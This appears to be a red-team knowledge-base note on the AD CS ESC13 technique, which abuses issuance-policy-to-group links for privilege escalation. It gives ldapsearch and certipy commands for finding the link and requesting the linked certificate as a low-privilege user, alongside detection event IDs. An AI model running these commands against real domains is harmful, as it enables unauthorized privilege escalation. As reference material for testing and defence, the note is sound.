---
note_id: AD-4C-07
title: "AD CS ESC13 (issuance-policy group mapping)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, certify]
canvas_node_id: 4e4edc51b1a2
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# AD CS ESC13 (issuance-policy group mapping)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Review issuance-policy OID mappings and correlate issued policies with certificate-authentication and authorization decisions.

---

### Affected object / attribute
**`msDS-OIDToGroupLink`** linking an issuance policy OID to a privileged group.

### Concept (deep)
A certificate from the linked template grants the **group’s privileges in the token**.

### Commands
```bash
# ── Enumerate the OID group link ─────────────────────────────────────
ldapsearch -H ldap://10.10.10.5 -x -D 'lowpriv@corp.local' -w 'Password123!' \
  -b "CN=OID,CN=Public Key Services,CN=Services,DC=corp,DC=local" \
  msDS-OIDToGroupLink

# ── Request the linked template ──────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template LinkedTemplate
```

### Detection
OID group links to **Domain Admins/EA**; **5136** on OID objects; **4886** for the policy template.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
